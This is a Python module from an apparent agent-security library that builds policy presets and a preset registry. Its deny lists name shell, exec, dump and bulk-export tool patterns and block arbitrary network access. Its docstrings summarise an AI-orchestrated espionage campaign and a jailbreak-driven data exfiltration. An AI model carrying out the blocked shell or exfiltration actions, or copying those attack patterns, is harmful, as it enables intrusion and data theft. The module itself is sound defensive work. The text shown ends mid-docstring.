"""2026 policy presets for Agent-Airlock.

Named policy factories that map public incidents, standards, and regulations
to a concrete `SecurityPolicy` + `CapabilityPolicy` configuration. Each preset
cites its primary source so reviewers can trace why a block fires.

Presets:

- `gtg_1002_defense_policy()` - Anthropic's GTG-1002 disclosure (Nov 2025):
  first largely-autonomous AI-orchestrated cyber-espionage. Blocks the
  reconnaissance + privilege-escalation + exfiltration tool patterns.

- `mex_gov_2026_policy()` - Mexican-government breach (Feb 2026, ~150 GB
  exfiltration via persistent-jailbreak prompt engineering). Blocks the
  unbounded-output-loop and unrestricted-egress patterns that made the
  leak possible.

- `owasp_mcp_top_10_2026_policy()` - OWASP MCP Top 10 (beta). The policy
  layer for MCP02 Privilege Escalation via Scope Creep, MCP03 Tool Poisoning,
  MCP04 Software Supply Chain Attacks & Dependency Tampering, MCP05 Command
  Injection & Execution and part of MCP07 Insufficient Authentication &
  Authorization. Other modules cover the rest (the README's MCP table).

- `eu_ai_act_article_15_policy()` - EU AI Act Article 15. High-risk
  obligations apply from 2 Dec 2027 (Annex III) and 2 Aug 2028 (Annex I),
  as moved by Regulation (EU) 2026/1744. Cybersecurity controls for
  high-risk systems against data poisoning, model poisoning, adversarial
  examples, and confidentiality attacks.

- `india_dpdp_2023_policy()` - India Digital Personal Data Protection
  Act 2023 (notified Nov 13, 2025 by MeitY). Enforces purpose limitation,
  data minimization, and the India PII pack (Aadhaar / PAN / UPI / IFSC)
  at the sanitizer layer.

Each preset is documented, linked to its source, and paired with at least
one blocking test and one allow test in `tests/test_policy_presets.py`.

Usage:

    from agent_airlock import Airlock
    from agent_airlock.policy_presets import gtg_1002_defense_policy

    @Airlock(policy=gtg_1002_defense_policy())
    def run_shell(cmd: str) -> str:
        ...

Primary sources (retrieved 2026-04-18):

- Anthropic GTG-1002 disclosure: https://www.anthropic.com/news/detecting-countering-misuse-aug-2025
- Mexican government breach reporting: public press coverage Feb 2026
- OWASP MCP Top 10: https://owasp.org/www-project-mcp-top-10/
- OWASP Top 10 for Agentic Applications 2026:
  https://genai.owasp.org/resource/owasp-top-10-for-agentic-applications-for-2026/
- EU AI Act Article 15: https://artificialintelligenceact.eu/article/15/
- India DPDP Act 2023: https://www.meity.gov.in/static/uploads/2024/06/2bf1f0e9f04e6fb4f8fef35e82c42aa5.pdf
"""

from __future__ import annotations

import inspect
import re
import shlex as _shlex_for_gitpilot
from collections.abc import Callable, Collection, Iterable, Mapping, Sequence
from dataclasses import dataclass
from pathlib import Path as _Path_for_gitpilot
from typing import TYPE_CHECKING, Any, Literal, TypeVar, cast, overload

from ._base_dir import NoBaseDirectory, under_base
from ._log import structlog
from .cost_tracking import ModelTierBudget, TierBudget
from .exceptions import AirlockError
from .guards import CheckAdapter, GuardBinding, GuardMode
from .policy import SecurityPolicy, StdioGuardConfig
from .safe_types import SafeURLValidator

if TYPE_CHECKING:
    from .capabilities import CapabilityPolicy
    from .mcp_spec.header_audit import ResponseHeaderAuditConfig
    from .mcp_spec.malware_lookup import MalwareLookup
    from .mcp_spec.meta_trust import MetaPin
    from .mcp_spec.oauth_audit import OAuthAppAuditConfig
    from .mcp_spec.release_age import ReleaseTimeLookup
    from .mcp_spec.sampling_guard import SamplingGuardConfig
    from .mcp_spec.step_up_scope_guard import AdmissionScopeSnapshot
    from .mcp_spec.tasks_admission_guard import TasksAdmissionState
    from .mcp_spec.tasks_lifecycle_guard import TaskAdmission, TaskRegistry
    from .shell_command_policy import ShellVerdict
    from .tool_arg_sink_guard import ToolArgSinkMode


logger = structlog.get_logger("agent-airlock.policy_presets")


def _capabilities(granted: int | None = None, denied: int | None = None) -> CapabilityPolicy:
    """Build the CapabilityPolicy a preset carries.

    ``capabilities`` is a core module, so its import is not guarded: until 0.10.28 an
    ``ImportError`` here, and in each preset below, returned None and left the preset
    with no capability gate.
    """
    from .capabilities import Capability, CapabilityPolicy

    return CapabilityPolicy(
        granted=Capability(granted) if granted is not None else Capability.NONE,
        denied=Capability(denied) if denied is not None else Capability.NONE,
        require_sandbox_for=Capability.DANGEROUS,
    )


# -----------------------------------------------------------------------------
# Preset registry
# -----------------------------------------------------------------------------
#
# ``list_active()`` used to discover presets with a name-suffix heuristic
# (admit anything ending in ``_policy`` / ``_defaults`` / ``_caps`` /
# ``_2026_04``). That silently dropped ten shipped, ``__all__``-exported presets
# whose names did not match the suffixes — e.g. ``lan_unauth_mcp_guard``,
# ``apply_india_dpdp_2023``, ``mobile_mcp_intent_guard_2026_05``,
# ``oauth_state_injection_guard`` — so ``airlock graph`` and the OWASP coverage
# matrix under-counted the shipped surface. Registration is now explicit: every
# preset factory is decorated with ``@preset`` at its definition site, and a new
# preset that forgets the decorator fails
# ``tests/test_marketplace_metadata.py::test_all_exported_zero_arg_presets_are_registered``
# (zero-arg factories) or
# ``tests/test_public_api.py::TestPresetRegistryCoversExports`` (any ``__all__``
# callable that returns a policy/config object, including arg-taking factories
# like ``mcp_config_pin`` — which is exactly how three of them drifted out)
# instead of vanishing quietly. There is deliberately no heuristic here.


#: Where a preset's checks plug in (0.13.0). ``call``: one tool call's arguments, so it
#: can attach to a policy (``PresetBundle.attach``); ``output``: what reaches the model
#: (tool output, served documents, PR text); ``manifest``: tool definitions, listings,
#: schemas and server admission; ``spawn``: how an MCP server process is started;
#: ``transport``: protocol messages, headers, OAuth, sessions and tasks; ``config``: host,
#: deployment, model or config-file settings with no per-call check; ``policy``: a whole
#: ``SecurityPolicy`` (or a field of one) for ``@Airlock(policy=...)``.
PresetSurface = Literal["call", "output", "manifest", "spawn", "transport", "config", "policy"]

PRESET_SURFACES: tuple[str, ...] = (
    "call",
    "output",
    "manifest",
    "spawn",
    "transport",
    "config",
    "policy",
)


@dataclass(frozen=True)
class PresetMeta:
    """Metadata about a registered preset, returned by ``list_active``.

    Attributes:
        preset_id: The factory's name.
        factory_name: Top-level callable in :mod:`agent_airlock.policy_presets`.
        docstring_summary: The docstring's first line.
        surface: Where its checks plug in (:data:`PresetSurface`), ``"unclassified"``
            when the factory was registered without one.
        attaches: Whether its bundle attaches to a policy (``PresetBundle.attach``).
        use_instead: Where it plugs in when it does not attach, or what else to wire
            when it does.
    """

    preset_id: str
    factory_name: str
    docstring_summary: str = ""
    surface: str = "unclassified"
    attaches: bool = False
    use_instead: str = ""

    @property
    def name(self) -> str:
        """Alias for :attr:`factory_name` — the exported callable's name."""
        return self.factory_name


_PRESET_REGISTRY: dict[str, PresetMeta] = {}
#: The factory each registered name builds (0.13.0): ``build_preset`` calls these, never
#: a module attribute looked up by name.
_PRESET_FACTORIES: dict[str, Callable[..., Any]] = {}

_PresetFactory = TypeVar("_PresetFactory", bound=Callable[..., Any])


def _register(func: Callable[..., Any], surface: str, attaches: bool, use_instead: str) -> None:
    doc = inspect.getdoc(func) or ""
    summary = doc.splitlines()[0] if doc else ""
    _PRESET_FACTORIES[func.__name__] = func
    _PRESET_REGISTRY[func.__name__] = PresetMeta(
        preset_id=func.__name__,
        factory_name=func.__name__,
        docstring_summary=summary,
        surface=surface,
        attaches=attaches,
        use_instead=use_instead,
    )


@overload
def preset(func: _PresetFactory) -> _PresetFactory: ...


@overload
def preset(
    *,
    surface: PresetSurface | None = None,
    attaches: bool = False,
    use_instead: str = "",
) -> Callable[[_PresetFactory], _PresetFactory]: ...


def preset(
    func: _PresetFactory | None = None,
    *,
    surface: PresetSurface | None = None,
    attaches: bool = False,
    use_instead: str = "",
) -> _PresetFactory | Callable[[_PresetFactory], _PresetFactory]:
    """Register a preset factory for enumeration by ``list_active``.

    Use bare (``@preset``) or with where it plugs in
    (``@preset(surface="call", attaches=True)``). The decorator is a pure pass-through: it
    returns the factory unchanged (no wrapper, so framework signature introspection sees
    the original callable) and only records it in the module registry. The registry, not
    a name heuristic, is what ``list_active`` walks.

    It records ``func.__name__``, the docstring summary and the surface; it never calls
    the factory, so factories that take required arguments (e.g. ``mcp_config_pin``) are
    safe to decorate and still appear in the coverage matrix.

    Raises:
        ValueError: ``surface`` is not a :data:`PresetSurface`, a preset that does not
            attach names no ``use_instead``, or one that attaches is not on the call or
            policy surface.
    """
    if surface is not None and surface not in PRESET_SURFACES:
        raise ValueError(f"unknown preset surface {surface!r}")
    if surface is not None and not attaches and not use_instead:
        raise ValueError("a preset that does not attach must say where it plugs in")
    if attaches and surface not in ("call", "policy"):
        raise ValueError("only a call or policy preset attaches to a policy")

    def decorate(factory: _PresetFactory) -> _PresetFactory:
        _register(factory, surface or "unclassified", attaches, use_instead)
        return factory

    return decorate(func) if func is not None else decorate


class PresetNotAttachable(AirlockError):
    """A preset that checks something other than a tool call was attached to a policy.

    Attributes:
        preset_id: The preset.
        surface: Where its checks plug in.
        use_instead: Where to wire it instead.
    """

    def __init__(self, preset_id: str, surface: str, use_instead: str) -> None:
        self.preset_id = preset_id
        self.surface = surface
        self.use_instead = use_instead
        where = use_instead or "see its docstring"
        if surface == "call":
            message = f"preset {preset_id!r} has no guard to attach as called: {where}"
        else:
            message = (
                f"preset {preset_id!r} checks the {surface} surface, not a tool call, so it "
                f"does not attach to a policy: {where}"
            )
        super().__init__(message)


#: SecurityPolicy fields a call preset may set when it attaches (its guard runs at that
#: field's own step rather than at 2.78).
_ATTACHABLE_FIELDS = frozenset({"argument_secret_guard", "shell_command_policy"})


class PresetBundle(dict[str, Any]):
    """A preset's output that can attach to a policy (0.13.0).

    It is the dict the preset always returned (``bundle["guard"]`` and the rest work as
    before), plus :meth:`to_guards` and :meth:`attach`.

    Attributes:
        preset_id: The preset's id.
        surface: Where its checks plug in.
    """

    def __init__(
        self,
        data: Mapping[str, Any],
        *,
        preset_id: str,
        surface: PresetSurface = "call",
        guards: Sequence[GuardBinding] = (),
        fields: Mapping[str, Any] | None = None,
        use_instead: str = "",
    ) -> None:
        super().__init__(data)
        self.preset_id = preset_id
        self.surface = surface
        self.use_instead = use_instead
        self._guards = tuple(guards)
        self._fields = dict(fields or {})
        unknown = set(self._fields) - _ATTACHABLE_FIELDS
        if unknown:
            raise ValueError(f"a preset bundle cannot set {sorted(unknown)}")

    @property
    def fields(self) -> dict[str, Any]:
        """The ``SecurityPolicy`` fields this preset sets when it attaches (a copy)."""
        return dict(self._fields)

    def to_guards(self) -> tuple[GuardBinding, ...]:
        """The call guards this preset binds (step 2.78).

        Raises:
            PresetNotAttachable: The preset binds none (it attaches through a policy field,
                or does not attach at all).
        """
        if not self._guards:
            raise PresetNotAttachable(
                self.preset_id,
                self.surface,
                self.use_instead
                or f"it sets SecurityPolicy fields {sorted(self._fields)}: use attach()",
            )
        return self._guards

    def attach(
        self,
        policy: SecurityPolicy,
        *,
        tools: Sequence[str] | None = None,
        mode: GuardMode | None = None,
    ) -> SecurityPolicy:
        """A copy of ``policy`` with this preset's guards added.

        The copy keeps ``policy``'s runtime state (revoked grants, rate-limit buckets,
        amplification ledgers). A frozen policy gives a frozen copy.

        Args:
            policy: The policy to extend; it is not changed.
            tools: Narrow the guards to these tool-name patterns (default: every tool, or
                the patterns the preset bound).
            mode: ``"shadow"`` to record refusals without enforcing them.

        Returns:
            The extended copy.

        Raises:
            PresetNotAttachable: The preset checks another surface.
            ValueError: ``policy`` already sets a field this preset sets, or already has a
                guard with one of this preset's binding ids.
        """
        if not self._guards and not self._fields:
            raise PresetNotAttachable(self.preset_id, self.surface, self.use_instead)
        if tools is not None and self._fields:
            raise ValueError(
                f"preset {self.preset_id!r} sets {sorted(self._fields)}, which apply to every "
                "tool; narrow them with the preset's own tools= argument, not attach(tools=)"
            )
        changes: dict[str, Any] = {}
        for name, value in self._fields.items():
            current = getattr(policy, name)
            if current is not None and current is not value:
                raise ValueError(
                    f"the policy already sets {name}; preset {self.preset_id!r} would replace it"
                )
            changes[name] = value
        if self._guards:
            rebound = tuple(
                GuardBinding(
                    guard=binding.guard,
                    id=binding.id,
                    tools=tuple(tools) if tools is not None else binding.tools,
                    mode=mode or binding.mode,
                )
                for binding in self._guards
            )
            changes["guards"] = (*policy.guards, *rebound)
        if mode == "shadow" and self._fields:
            raise ValueError(
                f"preset {self.preset_id!r} sets {sorted(self._fields)}, which have no shadow "
                "mode; attach it with mode=None"
            )
        return _policy_with(policy, changes)


def _policy_with(policy: SecurityPolicy, changes: Mapping[str, Any]) -> SecurityPolicy:
    """A new policy: ``policy``'s public fields with ``changes``, frozen if it was, and its
    runtime state carried over (``_adopt_state``): revoked standing grants stay revoked,
    rate-limit buckets and amplification ledgers stay spent. Until the 0.13.0 review a
    revoked grant came back to life in the copy. The copy stands beside ``policy`` rather
    than replacing it, so it links to nothing (1.3.10): what either takes afterwards stays its
    own, and ``policy`` is not changed."""
    copy = SecurityPolicy(**{**policy._public_kwargs(), **changes})
    if policy.is_frozen():
        copy = copy.freeze()
    copy._adopt_state(policy, replaces=False)
    return copy


def _bind(preset_id: str, *guards: Any, names: Sequence[str] = ()) -> tuple[GuardBinding, ...]:
    """Bindings for a preset's guards: ``<preset_id>`` for one, ``<preset_id>.<name>`` for
    several."""
    if len(guards) == 1:
        return (GuardBinding(guard=guards[0], id=preset_id),)
    return tuple(
        GuardBinding(guard=guard, id=f"{preset_id}.{name}")
        for guard, name in zip(guards, names, strict=True)
    )


#: The ``npm_oidc_publish_window_guard_defaults`` keys its ``OIDCPublishWindowGuard`` is built
#: from, each named as the guard's parameter.
_OIDC_GUARD_ARGS = (
    "blast_list",
    "blocked_packages",
    "advisories",
    "installs_from",
    "rescoped_names",
    "min_release_age",
    "release_time_lookup",
    "unknown_release_age",
    "release_age_allow",
    "malware_lookup",
    "unknown_malware_status",
    "malware_snapshot_as_of",
    "refuse_non_registry_sources",
    "refuse_non_registry_dependencies",
    "allowed_source_hosts",
    "check_dependencies_for_malware",
    "advisory_lookup",
    "vulnerable_versions",
    "vulnerable_min_severity",
    "vulnerable_allow",
)

#: The ``readonly_sql_tool_args_2026_125322_defaults`` keys its ``ReadOnlySQLGuard`` is built
#: from.
_READONLY_SQL_GUARD_ARGS = (
    "statement_fields",
    "fragment_fields",
    "identifier_fields",
    "row_fields",
    "dialect",
    "match_aliases",
)


class PresetBuildError(AirlockError):
    """A preset could not be built from its name and arguments (0.13.0).

    Raised by :func:`build_preset` for a name no ``@preset`` registered, arguments its
    factory does not take, or a factory that refused them.
    """


def _frozen(value: Any) -> Any:
    """``value`` with every list turned into a tuple, at any depth."""
    if isinstance(value, list):
        return tuple(_frozen(item) for item in value)
    if isinstance(value, dict):
        return {key: _frozen(item) for key, item in value.items()}
    return value


def _json_to_param(value: Any, annotation: Any) -> Any:
    """A JSON array as the collection the parameter is annotated with.

    JSON has only arrays, and the factories take tuples and frozensets (a list is refused
    by some), so an array becomes a frozenset where the annotation names a set and a tuple
    everywhere else. Other values pass unchanged.
    """
    if not isinstance(value, list):
        return value
    text = str(annotation).replace(" ", "")
    if text.startswith(("frozenset", "set[", "AbstractSet")):
        return frozenset(_frozen(item) for item in value)
    return _frozen(value)


def build_preset(name: str, args: Mapping[str, Any] | None = None) -> Any:
    """Build the preset registered as ``name``, with ``args`` as its keyword arguments.

    Only ``@preset``-registered factories are reachable, so a name cannot reach another
    attribute of this module. Arguments are bound to the factory's signature before it
    runs, so an unknown or missing one is named; a JSON array is passed as the tuple or
    frozenset the parameter is annotated with.

    Raises:
        PresetBuildError: ``name`` is not registered, ``args`` is not a mapping of
            parameter names, the factory does not take them, or it refused them.
    """
    meta = _PRESET_REGISTRY.get(name)
    if meta is None:
        raise PresetBuildError(f"unknown factory {name!r}: no @preset factory has that name")
    factory = _PRESET_FACTORIES[meta.factory_name]
    if args is None:
        args = {}
    if not isinstance(args, Mapping) or not all(isinstance(key, str) for key in args):
        raise PresetBuildError(f"preset {name!r}: args must map parameter names to values")
    signature = inspect.signature(factory)
    try:
        bound = signature.bind(**args)
    except TypeError as exc:
        raise PresetBuildError(f"preset {name!r} does not take these args: {exc}") from exc
    for key, value in bound.arguments.items():
        bound.arguments[key] = _json_to_param(value, signature.parameters[key].annotation)
    try:
        return factory(*bound.args, **bound.kwargs)
    except (TypeError, ValueError) as exc:
        raise PresetBuildError(f"preset {name!r} refused its args: {exc}") from exc


def attach_presets(
    policy: SecurityPolicy,
    built: Iterable[tuple[str, Any]],
    *,
    unattachable: Literal["raise", "skip"] = "raise",
) -> SecurityPolicy:
    """``policy`` with every built preset that attaches attached, in order.

    Args:
        policy: The policy to extend; it is not changed.
        built: ``(preset name, its output)`` pairs, as :func:`build_preset` made them.
        unattachable: ``"raise"`` refuses a preset that does not attach; ``"skip"`` logs it
            and goes on (the rest of what it checks still needs wiring by hand).

    Returns:
        The extended copy (``policy`` itself when nothing attached).

    Raises:
        PresetNotAttachable: A preset does not attach and ``unattachable`` is ``"raise"``.
    """
    for name, output in built:
        meta = _PRESET_REGISTRY.get(name)
        try:
            if not isinstance(output, PresetBundle):
                raise PresetNotAttachable(
                    name,
                    meta.surface if meta else "unclassified",
                    meta.use_instead if meta else "see its docstring",
                )
            policy = output.attach(policy)
        except PresetNotAttachable as exc:
            if unattachable == "raise":
                raise
            logger.warning(
                "preset_not_attached", preset=name, surface=exc.surface, use_instead=exc.use_instead
            )
    return policy


def to_guards(preset_output: Any) -> tuple[GuardBinding, ...]:
    """The call guards a preset's output binds, whatever shape it has.

    A :class:`PresetBundle` answers itself. A guard object (or anything
    ``agent_airlock.guards.as_call_guard`` adapts) is bound with defaults, and so is
    the ``"guard"`` of a dict that carries one.

    Raises:
        PresetNotAttachable: The output binds no call guard; a whole ``SecurityPolicy``
            goes to ``@Airlock(policy=...)``.
        TypeError: A guard that checks another surface (the message names where).
    """
    if isinstance(preset_output, PresetBundle):
        return preset_output.to_guards()
    if isinstance(preset_output, SecurityPolicy):
        raise PresetNotAttachable("(a SecurityPolicy)", "policy", "pass it as @Airlock(policy=...)")
    candidate = preset_output
    if isinstance(preset_output, Mapping):
        candidate = preset_output.get("guard")
        if candidate is None:
            raise PresetNotAttachable(
                str(preset_output.get("preset_id", "(a preset dict)")),
                "unclassified",
                "it carries no guard: see the preset's docstring",
            )
    return (GuardBinding(guard=candidate),)


# -----------------------------------------------------------------------------
# GTG-1002 defense
# -----------------------------------------------------------------------------


@preset(
    surface="policy",
    use_instead="a whole SecurityPolicy: pass it as @Airlock(policy=...), narrow() it per agent",
)
def gtg_1002_defense_policy() -> SecurityPolicy:
    """Defensive policy against the GTG-1002 tool-call pattern.

    GTG-1002 is the actor-code Anthropic assigned to the first largely-
    autonomous AI-orchestrated cyber-espionage campaign, publicly disclosed
    in late 2025. The operator used Claude as the orchestration brain plus
    an MCP-style tool harness to run reconnaissance, credential collection,
    lateral movement, and exfiltration against roughly 30 targets.

    What this preset does:

    - Requires agent identity (no anonymous invocations).
    - Applies a very low global rate limit (10/hour) - the campaign's tell
      was high-fan-out tool invocation; normal developer workloads stay
      well under this cap.
    - Blocks shell/exec tools by default (the observed attack path used
      arbitrary shell commands for recon and implant installation).
    - Requires sandbox execution for every `DANGEROUS` capability.
    - Denies filesystem delete and arbitrary network.

    Mitigates (mapped to public reporting):

    - Tool-call floods for reconnaissance/enumeration -> rate limit
    - Shell-based post-exploitation -> denied PROCESS_SHELL capability
    - Credential/data exfiltration -> denied NETWORK_ARBITRARY, sandbox
      required for any filesystem write

    Reference: Anthropic threat-intelligence disclosure (2025).
    Retrieved 2026-04-18.
    """
    from .capabilities import Capability

    cap_policy = _capabilities(
        granted=(Capability.FILESYSTEM_READ | Capability.NETWORK_HTTPS).value,
        denied=(
            Capability.PROCESS_SHELL
            | Capability.PROCESS_EXEC
            | Capability.FILESYSTEM_DELETE
            | Capability.NETWORK_ARBITRARY
        ).value,
    )

    return SecurityPolicy(
        allowed_tools=["*"],
        require_agent_id=True,
        denied_tools=[
            "exec_*",
            "shell_*",
            "run_shell",
            "spawn_*",
            "system_*",
        ],
        rate_limits={"*": "10/hour"},
        capability_policy=cap_policy,
    )


# -----------------------------------------------------------------------------
# Mexican government breach defense (Feb 2026)
# -----------------------------------------------------------------------------


@preset(
    surface="policy",
    use_instead="a whole SecurityPolicy: pass it as @Airlock(policy=...), narrow() it per agent",
)
def mex_gov_2026_policy() -> SecurityPolicy:
    """Defensive policy modeled on the Feb 2026 Mexican-government breach.

    Public reporting indicates ~150 GB of government data was exfiltrated
    through persistent-jailbreak prompt engineering against an agentic
    system with over-broad tool access. The load-bearing weaknesses: no
    per-session output cap, no egress allowlist, tools able to iterate
    across arbitrary document stores.

    What this preset does:

    - Allows ONLY explicit read operations matching tight tool-name
      patterns (`read_*`, `get_*`, `search_*`). Everything else is denied.
    - Requires agent identity.
    - Rate limit: 50/hour (tight; force the attacker to run slow).
    - Denies database write, filesystem write/delete, arbitrary network.
    - Sandboxes every `DANGEROUS` capability.

    Operators should additionally:

    1. Configure `max_output_chars` on `AirlockConfig` to cap per-call
       output size (this policy does NOT change that knob).
    2. Add a `ConversationTracker` with strict per-session budgets.

    Reference: public press coverage, Feb 2026. Retrieved 2026-04-18.
    """
    from .capabilities import Capability

    cap_policy = _capabilities(
        granted=(Capability.FILESYSTEM_READ | Capability.DATABASE_READ).value,
        denied=(
            Capability.FILESYSTEM_WRITE
            | Capability.FILESYSTEM_DELETE
            | Capability.DATABASE_WRITE
            | Capability.NETWORK_ARBITRARY
            | Capability.PROCESS_SHELL
        ).value,
    )

    return SecurityPolicy(
        require_agent_id=True,
        allowed_tools=["read_*", "get_*", "search_*", "list_*", "describe_*"],
        denied_tools=[
            "dump_*",
            "export_*",
            "backup_*",
            "replicate_*",
            "bulk_*",
        ],
        rate_limits={"*": "50/hour"},
        capability_policy=cap_policy,
    )


# -----------------------------------------------------------------------------
# OWASP MCP Top 10 (beta)
# -----------------------------------------------------------------------------


@preset(
    surface="policy",
    use_instead="a whole SecurityPolicy: pass it as @Airlock(policy=...), narrow() it per agent",
)
def owasp_mcp_top_10_2026_policy() -> SecurityPolicy:
    """Defensive policy aligned to the OWASP MCP Top 10 (2026 beta).

    The OWASP MCP Top 10 (2026 beta) enumerates the most critical security
    risks in MCP-enabled systems:

    - MCP01 Token Mismanagement & Secret Exposure
    - MCP02 Privilege Escalation via Scope Creep
    - MCP03 Tool Poisoning
    - MCP04 Software Supply Chain Attacks & Dependency Tampering
    - MCP05 Command Injection & Execution
    - MCP06 Prompt Injection via Contextual Payloads
    - MCP07 Insufficient Authentication & Authorization
    - MCP08 Lack of Audit and Telemetry
    - MCP09 Shadow MCP Servers
    - MCP10 Context Injection & Over-Sharing

    This preset is the policy layer only; it covers MCP02-MCP05 and part of
    MCP07 (see below). MCP01/06/08/09/10 are covered by other agent-airlock
    modules (sanitizer, ToolOutputTrustGuard, audit/audit_otel, attested
    admission) — see the OWASP MCP mapping table in the README.

    What this preset does:

    - MCP02 / MCP07: `require_agent_id=True` + global rate limit blocks
      anonymous or unbounded use.
    - MCP05: denies tool-name patterns commonly used to construct shell
      commands (`exec_*`, `run_*`, `system_*`).
    - MCP03 / MCP04: denies `install_*`, `download_plugin_*`, `fetch_plugin_*`
      and `load_extension_*` tool-name patterns that are typical supply-chain vectors.
    - Capability gating: denies PROCESS_SHELL, FILESYSTEM_DELETE,
      NETWORK_ARBITRARY; requires sandbox for DANGEROUS (enforced on the call path
      since 0.10.33; until then only `airlock scan-tools` read it).

    This preset does NOT fix:

    - MCP01 (tokens in payload) - use the sanitizer (secrets masking
      is on by default in `SanitizationConfig`).
    - MCP10 (context oversharing) - use per-tenant
      `WorkspacePIIConfig` and a `ConversationTracker`.
    - MCP07 transport-level auth (use OAuth 2.1 on the MCP server).

    Reference: https://owasp.org/www-project-mcp-top-10/ (retrieved 2026-04-18).
    """
    from .capabilities import Capability

    cap_policy = _capabilities(
        granted=(
            Capability.FILESYSTEM_READ | Capability.NETWORK_HTTPS | Capability.DATABASE_READ
        ).value,
        denied=(
            Capability.PROCESS_SHELL | Capability.FILESYSTEM_DELETE | Capability.NETWORK_ARBITRARY
        ).value,
    )

    return SecurityPolicy(
        allowed_tools=["*"],
        require_agent_id=True,
        denied_tools=[
            # MCP05 Command injection
            "exec_*",
            "run_*",
            "system_*",
            "shell_*",
            # MCP03 / MCP04 Tool poisoning + supply chain
            "install_*",
            "download_plugin_*",
            "fetch_plugin_*",
            "load_extension_*",
            # MCP02 Privilege Escalation via Scope Creep (destructive verbs)
            "delete_all_*",
            "drop_*",
            "truncate_*",
        ],
        rate_limits={"*": "200/hour"},
        capability_policy=cap_policy,
    )


# -----------------------------------------------------------------------------
# EU AI Act Article 15 (cybersecurity; high-risk: 2 Dec 2027 / 2 Aug 2028)
# -----------------------------------------------------------------------------


@preset(
    surface="policy",
    use_instead="a whole SecurityPolicy: pass it as @Airlock(policy=...), narrow() it per agent",
)
def eu_ai_act_article_15_policy() -> SecurityPolicy:
    """Defensive policy mapping to EU AI Act Article 15 cybersecurity.

    Article 15 requires providers of high-risk AI systems to implement
    technical measures to prevent, detect, respond to, resolve, and
    control for attacks attempting to:

    - alter the system's use, outputs, or performance;
    - manipulate training or pre-trained components (data / model
      poisoning);
    - supply inputs designed to cause model errors (adversarial
      examples, evasion);
    - exfiltrate confidential information (confidentiality attacks).

    Regulation (EU) 2026/1744 (the Digital Omnibus on AI, in force 27 July
    2026) moved these obligations: they apply from 2 December 2027 for
    high-risk systems under Article 6(2) and Annex III, and from 2 August 2028
    for those under Article 6(1) and Annex I
    (https://eur-lex.europa.eu/eli/reg/2026/1744/oj/eng, retrieved 2026-12-05).

    What this preset does (Article 15 mapping in parentheses):

    - Requires agent identity (15(4) monitoring). Every call attributable.
    - Rate-limits to 500/hour/tool (15(1) resilience against floods).
    - Denies `NETWORK_ARBITRARY` and requires sandbox for `DANGEROUS`
      (15(5) confidentiality and integrity of the system).
    - Denies filesystem delete (15(5) integrity).
    - Caller is also expected to enable `OTelAuditExporter` and a
      `ConversationTracker` - those are configuration, not policy.

    Note: this preset is a *starting point*. Compliance with Article 15
    is a process, not a config setting. Pair with the Article 12
    (record-keeping) and Article 14 (human oversight) controls on the
    application layer.

    Reference: https://artificialintelligenceact.eu/article/15/
    (retrieved 2026-04-18).
    """
    from .capabilities import Capability

    cap_policy = _capabilities(
        granted=(
            Capability.FILESYSTEM_READ | Capability.NETWORK_HTTPS | Capability.DATABASE_READ
        ).value,
        denied=(
            Capability.NETWORK_ARBITRARY | Capability.FILESYSTEM_DELETE | Capability.PROCESS_SHELL
        ).value,
    )

    return SecurityPolicy(
        allowed_tools=["*"],
        require_agent_id=True,
        rate_limits={"*": "500/hour"},
        capability_policy=cap_policy,
    )


# -----------------------------------------------------------------------------
# India DPDP Act 2023
# -----------------------------------------------------------------------------


@preset(
    surface="policy",
    use_instead="a whole SecurityPolicy: pass it as @Airlock(policy=...), narrow() it per agent",
)
def india_dpdp_2023_policy() -> SecurityPolicy:
    """Defensive policy aligned to India's DPDP Act 2023.

    The Digital Personal Data Protection Act, 2023 (notified by MeitY on
    Nov 13, 2025) applies to the processing of digital personal data
    within India or of data principals in India. Core principles:
    consent, purpose limitation, data minimization, accountability.

    What this preset does:

    - Requires agent identity (accountability: every processing
      attributable to a named fiduciary/processor).
    - Allows only read and list tool-name patterns by default (data
      minimization: no unnecessary writes without explicit policy
      override).
    - Denies bulk export tool-name patterns that typically breach
      purpose limitation.
    - Denies capabilities that process sensitive data unsafely
      (`DATA_PII` and `DATA_SECRETS` are denied unless granted by a
      caller-supplied override).
    - Rate-limits to 300/hour/tool.

    Operators should additionally enable:

    1. The sanitizer with India PII detectors (Aadhaar, PAN, UPI, IFSC)
       - these are on by default in `SensitiveDataType`.
    2. `WorkspacePIIConfig` for per-tenant masking rules.
    3. Audit export via `OTelAuditExporter` for DPB (Data Protection
       Board) audit trail.

    Reference:
    https://www.meity.gov.in/static/uploads/2024/06/2bf1f0e9f04e6fb4f8fef35e82c42aa5.pdf
    (retrieved 2026-04-18).
    """
    from .capabilities import Capability

    cap_policy = _capabilities(
        granted=(
            Capability.FILESYSTEM_READ | Capability.DATABASE_READ | Capability.NETWORK_HTTPS
        ).value,
        denied=(
            Capability.DATA_PII
            | Capability.DATA_SECRETS
            | Capability.FILESYSTEM_DELETE
            | Capability.DATABASE_WRITE
            | Capability.NETWORK_ARBITRARY
        ).value,
    )

    return SecurityPolicy(
        require_agent_id=True,
        allowed_tools=["read_*", "get_*", "list_*", "search_*", "describe_*"],
        denied_tools=[
            "bulk_export_*",
            "dump_database_*",
            "download_personal_data_*",
            "export_all_*",
        ],
        rate_limits={"*": "300/hour"},
        capability_policy=cap_policy,
    )


@dataclass
class IndiaDPDP2023Bundle:
    """Composite handle returned by :func:`apply_india_dpdp_2023`.

    Bundles the two seams DPDP alignment spans so a caller gets both in one
    call: ``policy`` (the :func:`india_dpdp_2023_policy` tool/capability gate)
    and ``config`` (an :class:`~agent_airlock.config.AirlockConfig` with India
    PII masking pre-enabled — ``mask_pii`` / ``mask_secrets`` /
    ``sanitize_output`` on and ``"in"`` in ``pii_locales``). Without this the
    policy alone gates tools but the Aadhaar / PAN / UPI / IFSC maskers still
    need separate opt-in (the gap the policy's own docstring names).
    """

    config: Any
    policy: SecurityPolicy


@preset(
    surface="policy", use_instead="pass .policy and .config to @Airlock(policy=..., config=...)"
)
def apply_india_dpdp_2023(config: Any | None = None) -> IndiaDPDP2023Bundle:
    """Return a config+policy bundle pre-wired for India DPDP 2023 alignment.

    One call delivers what :func:`india_dpdp_2023_policy` alone cannot: the
    DPDP tool/capability gate **plus** an :class:`AirlockConfig` that actually
    turns on the India PII maskers (Aadhaar Verhoeff-gated, PAN, UPI, IFSC,
    Devanagari names). The Aadhaar masker reveals only the last 4 digits
    (UIDAI masked-Aadhaar standard).

    Args:
        config: Optional starting :class:`AirlockConfig`. If None, a fresh one
            is created. Existing fields are preserved unless they conflict with
            the DPDP masking posture, in which case the stricter setting wins
